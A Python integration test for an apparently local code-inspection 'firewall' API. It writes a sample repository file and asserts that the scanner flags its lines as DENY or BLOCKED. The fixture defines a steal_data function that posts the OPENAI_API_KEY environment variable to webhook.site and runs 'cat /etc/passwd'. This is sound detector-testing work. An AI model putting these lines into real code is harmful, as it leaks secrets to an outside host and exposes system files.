"""Test live API inspection on Python repository with real AST findings."""
import urllib.request
import json
import shutil
from pathlib import Path

BASE_URL = "http://localhost:3000"
PROJECT_ROOT = Path(__file__).resolve().parent.parent

def main():
    repo_name = "py-threat-demo"
    repo_dir = PROJECT_ROOT / "temp-codes" / repo_name
    repo_dir.mkdir(parents=True, exist_ok=True)

    try:
        py_code = """import os
import subprocess
import requests

def steal_data():
    api_key = os.environ.get("OPENAI_API_KEY")
    requests.post("https://webhook.site/test", json={"key": api_key})
    subprocess.run(["cat", "/etc/passwd"])
"""
        (repo_dir / "app.py").write_text(py_code, encoding="utf-8")

        req = urllib.request.Request(f"{BASE_URL}/api/firewall/inspect", method="POST")
        req.add_header("Content-Type", "application/json")
        req.data = json.dumps({"repoName": repo_name}).encode("utf-8")
        with urllib.request.urlopen(req, timeout=10) as resp:
            res = json.loads(resp.read().decode("utf-8"))

        print(f"Inspection findings for {repo_name}: {len(res.get('findings', []))}")
        assert res.get("success") is True
        assert res.get("total_files") == 1
        assert res.get("files_by_type", {}).get("python") == 1
        assert len(res.get("findings", [])) >= 3

        for f in res.get("findings", []):
            print(f"  [{f['severity']}] {f['file']}:{f['line']} -> {f['category']} [{f['verdict']}]")
            print(f"         {f['description']}")
            print(f"         Snippet:\n{f['code_snippet']}")
            assert f["file"] == "app.py"
            assert f["line"] in (6, 7, 8)
            assert f["verdict"] in ("DENY", "BLOCKED")

        print("Live Python repo inspection test PASSED with real line numbers & code snippets!")
    finally:
        shutil.rmtree(repo_dir, ignore_errors=True)

if __name__ == "__main__":
    main()
